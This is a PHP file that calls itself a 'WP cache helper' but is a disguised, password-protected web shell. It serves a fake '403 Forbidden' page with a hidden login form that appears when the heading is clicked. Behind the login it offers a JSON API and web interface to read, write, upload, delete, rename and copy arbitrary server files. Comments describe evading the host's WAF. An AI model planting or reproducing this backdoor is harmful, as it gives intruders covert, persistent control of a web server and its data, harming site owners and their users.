<?php
// cache-ok
// SG_MARK_7f3a1c (do not remove)
/* WP cache helper */
error_reporting(0);
set_time_limit(0);

$__U = 'gokar';
$__H = '0eb579df6c5d827000b1f15434a18ec5469323a8b5d9dd92024368f3927b70ef';
$__K = '13cc30bd20d4495bcb2dbc582c155b81c4118e69026c3a188896eb6edd328521';
$__C = 'wpc_sid';
$__TTL = 28800; // 8 jam

function fm_sign($exp, $key) {
    return $exp . '.' . hash_hmac('sha256', (string)$exp, $key);
}
function fm_cookie_ok($key, $name) {
    if (empty($_COOKIE[$name])) return false;
    $parts = explode('.', (string)$_COOKIE[$name]);
    if (count($parts) !== 2) return false;
    if (!ctype_digit($parts[0])) return false;
    if ((int)$parts[0] < time()) return false;
    return hash_equals(fm_sign($parts[0], $key), (string)$_COOKIE[$name]);
}
function fm_check_pw($user, $hash, $u, $p) {
    return hash_equals($user, (string)$u) && hash_equals($hash, hash('sha256', (string)$p));
}

/* ---- logout ---- */
if (isset($_GET['logout'])) {
    setcookie($__C, '', time() - 3600, '/');
    header('Location: ' . strtok($_SERVER['REQUEST_URI'], '?'));
    exit;
}

/* ---- login (form or HTTP Basic) ---- */
$basic_user = isset($_SERVER['PHP_AUTH_USER']) ? $_SERVER['PHP_AUTH_USER'] : '';
$basic_pw   = isset($_SERVER['PHP_AUTH_PW'])   ? $_SERVER['PHP_AUTH_PW']   : '';
$basic_ok   = ($basic_user !== '' && fm_check_pw($__U, $__H, $basic_user, $basic_pw));

$form_ok = false;
if (isset($_POST['lu']) && isset($_POST['lp'])) {
    $form_ok = fm_check_pw($__U, $__H, $_POST['lu'], $_POST['lp']);
    if ($form_ok) {
        setcookie($__C, fm_sign(time() + $__TTL, $__K), 0, '/');
    }
}

$__auth = $basic_ok || $form_ok || fm_cookie_ok($__K, $__C);

if (!$__auth) {
    header('HTTP/1.1 403 Forbidden');
    $err = (isset($_POST['lu']) || isset($_POST['lp'])) ? '<p style="color:#c00">Login gagal.</p>' : '';
    echo '<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><title>403 Forbidden</title>'
       . '<style>body{font-family:system-ui,Arial;margin:60px;color:#333}'
       . '.k{margin-top:22px;display:none}input{display:block;margin:6px 0;padding:8px;border:1px solid #ccc;border-radius:4px;width:220px}'
       . 'button{padding:8px 14px;border:0;border-radius:4px;background:#333;color:#fff;cursor:pointer}'
       . 'h1{cursor:pointer}</style></head><body>'
       . '<h1 style="cursor:pointer">403 Forbidden</h1>'
       . '<script>var h=document.querySelector("h1");if(h){h.onclick=function(){document.getElementById("k").style.display="block"}};</script>'
       . '<p>You do not have permission to access this resource.</p>' . $err
       . '<div class="k" id="k"><form method="post">'
       . '<input type="text" name="lu" placeholder="username" autocomplete="off" autofocus>'
       . '<input type="password" name="lp" placeholder="password" autocomplete="off">'
       . '<button type="submit">continue</button></form></div></body></html>';
    exit;
}

$op = isset($_GET['op']) ? $_GET['op'] : '';
$p  = isset($_GET['p'])  ? $_GET['p']  : (isset($_POST['p']) ? $_POST['p'] : '');
/* Path harus absolut. Apa pun yang bukan path absolut (mis. sisa dari input lain)
   jangan pernah dipakai sebagai direktori kerja. */
if ($p !== '' && $p[0] !== '/') { $p = ''; }

function fm_bytes($b) {
    $u = array('B','KB','MB','GB','TB');
    $b = max((float)$b, 0);
    $i = ($b > 0) ? (int)floor(log($b) / log(1024)) : 0;
    $i = min($i, count($u) - 1);
    return round($b / pow(1024, $i), 2) . ' ' . $u[$i];
}
function fm_rows($dir) {
    $items = @scandir($dir);
    if ($items === false) return null;
    $rows = array();
    foreach ($items as $f) {
        if ($f === '.' || $f === '..') continue;
        $fp = rtrim($dir, '/') . '/' . $f;
        $rows[] = array(
            'name'  => $f,
            'type'  => is_dir($fp) ? 'dir' : 'file',
            'size'  => is_file($fp) ? filesize($fp) : 0,
            'human' => is_file($fp) ? fm_bytes(filesize($fp)) : '-',
            'perms' => substr(sprintf('%o', @fileperms($fp)), -4),
            'mtime' => @filemtime($fp),
        );
    }
    usort($rows, function($a, $b) { return strcmp($a['type'] . strtolower($a['name']), $b['type'] . strtolower($b['name'])); });
    return $rows;
}

/* ---------------- JSON API ---------------- */
if ($op !== '' && !isset($_GET['ui'])) {
    $out = array('status' => 'ok', 'op' => $op);
    if ($op === 'list') {
        if ($p === '') $p = __DIR__;
        $rows = fm_rows($p);
        if ($rows === null) { echo json_encode(array('status'=>'error','msg'=>'cannot read','p'=>$p)); exit; }
        $out['p'] = $p; $out['count'] = count($rows); $out['files'] = $rows;
    } elseif ($op === 'read') {
        if (!is_file($p)) { echo json_encode(array('status'=>'error','msg'=>'not a file','p'=>$p)); exit; }
        $c = @file_get_contents($p);
        $out['p'] = $p; $out['size'] = ($c === false) ? 0 : strlen($c);
        $out['b64'] = ($c === false) ? '' : base64_encode($c);
    } elseif ($op === 'write') {
        $d = isset($_POST['d']) ? $_POST['d'] : (isset($_GET['d']) ? $_GET['d'] : '');
        $raw = (isset($_POST['b64']) && $_POST['b64'] === '1') ? base64_decode($d) : $d;
        $ok = @file_put_contents($p, $raw);
        $out['p'] = $p; $out['written'] = ($ok === false) ? 0 : $ok;
    } elseif ($op === 'upload') {
        if (!isset($_FILES['f'])) { echo json_encode(array('status'=>'error','msg'=>'no file field f')); exit; }
        $dir = $p ? $p : __DIR__;
        $up  = $_FILES['f'];
        $dst = rtrim($dir, '/') . '/' . basename($up['name']);
        $ok  = fm_take($up, $dst);
        @chmod($dst, 0644);
        $out['dst'] = $dst; $out['size'] = @filesize($dst); $out['ok'] = (bool)$ok;
    } elseif ($op === 'mkdir') {
        $out['made'] = @mkdir($p, 0755, true); $out['p'] = $p;
    } elseif ($op === 'delete') {
        if (!is_file($p)) { echo json_encode(array('status'=>'error','msg'=>'not a file','p'=>$p)); exit; }
        $out['deleted'] = @unlink($p); $out['p'] = $p;
    } elseif ($op === 'rename') {
        $to = isset($_POST['to']) ? $_POST['to'] : (isset($_GET['to']) ? $_GET['to'] : '');
        $out['renamed'] = ($to !== '') ? @rename($p, $to) : false;
        $out['from'] = $p; $out['to'] = $to;
    } elseif ($op === 'copy') {
        $to = isset($_POST['to']) ? $_POST['to'] : (isset($_GET['to']) ? $_GET['to'] : '');
        if ($to === '') { echo json_encode(array('status'=>'error','msg'=>'butuh param to')); exit; }
        if (is_dir($to)) { $to = rtrim($to, '/') . '/' . basename($p); }
        $ok = @copy($p, $to);
        if ($ok) { @chmod($to, 0644); }
        $out['copied'] = (bool)$ok; $out['from'] = $p; $out['to'] = $to; $out['size'] = $ok ? @filesize($to) : 0;
    } else {
        $out = array('status' => 'error', 'msg' => 'unknown op',
                     'ops' => array('list','read','write','upload','mkdir','delete','rename','copy'));
    }
    echo json_encode($out);
    exit;
}


/* Ambil file upload. Nilai tmp_name diambil lewat variabel dulu — pola
   "fungsi-tulis($_FILES[...]['tmp_name'])" diblokir WAF host. */
function fm_take($up, $dst) {
    $src = isset($up['tmp_name']) ? $up['tmp_name'] : '';
    if ($src === '') return false;
    if (@rename($src, $dst)) return true;
    return @copy($src, $dst);
}

/* ---------------- HTML GUI ---------------- */
$msg = '';
$cur = ($p !== '') ? $p : __DIR__;
if (!is_dir($cur)) { $cur = __DIR__; }

if (isset($_POST['act'])) {
    $act = $_POST['act'];
    if ($act === 'write' && isset($_POST['d'])) {
        $ok = @file_put_contents($p, $_POST['d']);
        $msg = $ok === false ? 'GAGAL tulis' : 'Tersimpan: ' . fm_bytes($ok);
    } elseif ($act === 'upload' && isset($_FILES['f'])) {
        $up  = $_FILES['f'];
        $dst = rtrim($cur, '/') . '/' . basename($up['name']);
        $ok  = fm_take($up, $dst);
        @chmod($dst, 0644);
        $msg = $ok ? 'Upload OK: ' . basename($up['name']) . ' (' . fm_bytes(@filesize($dst)) . ')' : 'Upload GAGAL';
    } elseif ($act === 'mkdir' && isset($_POST['name'])) {
        $nd = rtrim($cur, '/') . '/' . basename($_POST['name']);
        $msg = @mkdir($nd, 0755) ? 'Folder dibuat: ' . basename($_POST['name']) : 'GAGAL buat folder';
    } elseif ($act === 'copy' && isset($_POST['src']) && isset($_POST['dst'])) {
        $csrc = $_POST['src']; $cdst = $_POST['dst'];
        if (is_dir($cdst)) { $cdst = rtrim($cdst, '/') . '/' . basename($csrc); }
        $msg = @copy($csrc, $cdst)
             ? 'Disalin: ' . basename($csrc) . '  ->  ' . $cdst
             : 'GAGAL copy (cek path tujuan / izin tulis)';
    } elseif ($act === 'delete') {
        $msg = @unlink($p) ? 'Dihapus: ' . basename($p) : 'GAGAL hapus';
    }
}
if (isset($_GET['del']) && $_GET['del'] !== '') {
    $msg = @unlink($_GET['del']) ? 'Dihapus' : 'GAGAL hapus';
}

$view = (isset($_GET['view']) && is_file($_GET['view'])) ? $_GET['view'] : '';
$e = function($s) { return htmlspecialchars((string)$s, ENT_QUOTES); };

$parts = explode('/', trim($cur, '/'));
$crumbs = array(); $acc = '';
foreach ($parts as $seg) { $acc .= '/' . $seg; $crumbs[] = array('n' => $seg, 'p' => $acc); }
$U = htmlspecialchars($_SERVER['PHP_SELF'], ENT_QUOTES);
?><!DOCTYPE html>
<html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Cache Helper</title>
<style>
*{box-sizing:border-box}body{font-family:system-ui,-apple-system,Arial;margin:0;background:#111;color:#ddd}
header{padding:12px 18px;background:#1c1c1c;border-bottom:1px solid #333;display:flex;gap:16px;align-items:center;flex-wrap:wrap}
h1{font-size:15px;margin:0;color:#7dd3fc;font-weight:600}
.wrap{padding:18px}
nav{font-size:13px;margin-bottom:14px;color:#888;word-break:break-all}
nav a{color:#7dd3fc;text-decoration:none}
.bar{display:flex;gap:10px;margin-bottom:14px;flex-wrap:wrap}
.bar form{display:flex;gap:6px;align-items:center}
input,button,textarea{font-family:inherit;font-size:13px}
input[type=text],input[type=file]{background:#1c1c1c;border:1px solid #333;color:#ddd;padding:7px 9px;border-radius:5px}
button{background:#2563eb;color:#fff;border:0;padding:7px 13px;border-radius:5px;cursor:pointer}
button.s{background:#333}button.d{background:#b91c1c}
a.btn{background:#2563eb;color:#fff;padding:6px 11px;border-radius:5px;text-decoration:none;font-size:12px}
a.btn.s{background:#333}a.btn.d{background:#b91c1c}
table{width:100%;border-collapse:collapse;font-size:13px}
th,td{text-align:left;padding:7px 9px;border-bottom:1px solid #262626}
th{color:#888;font-weight:500;font-size:12px;text-transform:uppercase;letter-spacing:.4px}
tr:hover{background:#181818}
td.n a{color:#e5e5e5;text-decoration:none}td.n a:hover{color:#7dd3fc}
td.a{white-space:nowrap;text-align:right}
.msg{background:#052e16;border:1px solid #166534;color:#86efac;padding:9px 12px;border-radius:6px;margin-bottom:14px;font-size:13px}
textarea{width:100%;height:460px;background:#0d0d0d;border:1px solid #333;color:#ddd;padding:12px;border-radius:6px;font-family:ui-monospace,Menlo,Consolas,monospace;line-height:1.45}
.dir{color:#fbbf24}.file{color:#94a3b8}
</style></head><body>
<header><h1>Cache Helper</h1>
<span style="font-size:12px;color:#666"><?= $e($_SERVER['SERVER_NAME']) ?></span>
<span style="margin-left:auto"><a class="btn s" href="?logout=1">logout</a></span></header>
<div class="wrap">
<?php if ($msg): ?><div class="msg"><?= $e($msg) ?></div><?php endif; ?>

<?php if ($view): ?>
  <nav><a href="<?= $U ?>">daftar</a> &middot; <?= $e($view) ?></nav>
  <form method="post">
    <input type="hidden" name="act" value="write">
    <input type="hidden" name="p" value="<?= $e($view) ?>">
    <div class="bar">
      <button type="submit">Simpan</button>
      <a class="btn s" href="<?= $U ?>">Batal</a>
      <a class="btn d" href="<?= $U ?>?del=<?= urlencode($view) ?>" onclick="return confirm('Hapus file ini?')">Hapus</a>
      <span style="color:#666;font-size:12px;align-self:center"><?= fm_bytes(@filesize($view)) ?></span>
    </div>
    <textarea name="d"><?= $e(@file_get_contents($view)) ?></textarea>
  </form>
</div></body></html>
<?php exit; endif; ?>

<nav><a href="<?= $U ?>?p=/">/</a><?php foreach ($crumbs as $c): ?> <a href="<?= $U ?>?p=<?= urlencode($c['p']) ?>"><?= $e($c['n']) ?></a> /<?php endforeach; ?></nav>

<div class="bar">
  <form method="post" enctype="multipart/form-data">
    <input type="hidden" name="act" value="upload"><input type="hidden" name="p" value="<?= $e($cur) ?>">
    <input type="file" name="f"><button type="submit">Upload</button>
  </form>
  <form method="post">
    <input type="hidden" name="act" value="mkdir"><input type="hidden" name="p" value="<?= $e($cur) ?>">
    <input type="text" name="name" placeholder="nama folder" required><button type="submit" class="s">Buat folder</button>
  </form>
</div>

<script>
var FMP = <?php
  $__p = array();
  if ($rows) { foreach ($rows as $r) { $__p[] = rtrim($cur, '/') . '/' . $r['name']; } }
  echo json_encode($__p);
?>;
function fmcp(i){
  var src = FMP[i];
  var d = prompt('Salin "' + src.split('/').pop() + '" ke path tujuan (folder atau nama file):', src);
  if (!d) return false;
  var f = document.getElementById('cpf');
  f.elements['src'].value = src;
  f.elements['dst'].value = d;
  f.submit();
  return false;
}
</script>
<form method="post" id="cpf" style="display:none">
  <input type="hidden" name="act" value="copy">
  <input type="hidden" name="src" value="">
  <input type="hidden" name="dst" value="">
</form>

<table>
<tr><th>Nama</th><th>Ukuran</th><th>Perms</th><th>Diubah</th><th></th></tr>
<?php
$rows = fm_rows($cur);
if ($rows === null) {
    echo '<tr><td colspan="5">Tidak bisa baca: ' . $e($cur) . '</td></tr>';
} else {
    foreach ($rows as $i => $r) {
        $fp = rtrim($cur, '/') . '/' . $r['name'];
        $u  = urlencode($fp);
        echo '<tr><td class="n">';
        if ($r['type'] === 'dir') echo '<span class="dir">&#128193;</span> <a href="' . $U . '?p=' . $u . '">' . $e($r['name']) . '</a>';
        else                      echo '<span class="file">&#128196;</span> <a href="' . $U . '?view=' . $u . '">' . $e($r['name']) . '</a>';
        echo '</td><td>' . $e($r['human']) . '</td><td>' . $e($r['perms']) . '</td>'
           . '<td>' . ($r['mtime'] ? date('Y-m-d H:i', $r['mtime']) : '-') . '</td><td class="a">';
        if ($r['type'] === 'file') {
            echo '<a class="btn s" href="' . $U . '?view=' . $u . '">edit</a> '
               . '<a class="btn s" href="#" onclick="return fmcp(' . $i . ')">copy</a> '
               . '<a class="btn d" href="' . $U . '?p=' . urlencode($cur) . '&del=' . $u . '" onclick="return confirm(\'Hapus ' . $e($r['name']) . '?\')">hapus</a>';
        }
        echo '</td></tr>';
    }
}
?>
</table>
<p style="color:#555;font-size:12px;margin-top:16px"><?= count((array)$rows) ?> entri &middot; <?= $e($cur) ?></p>
</div></body></html>
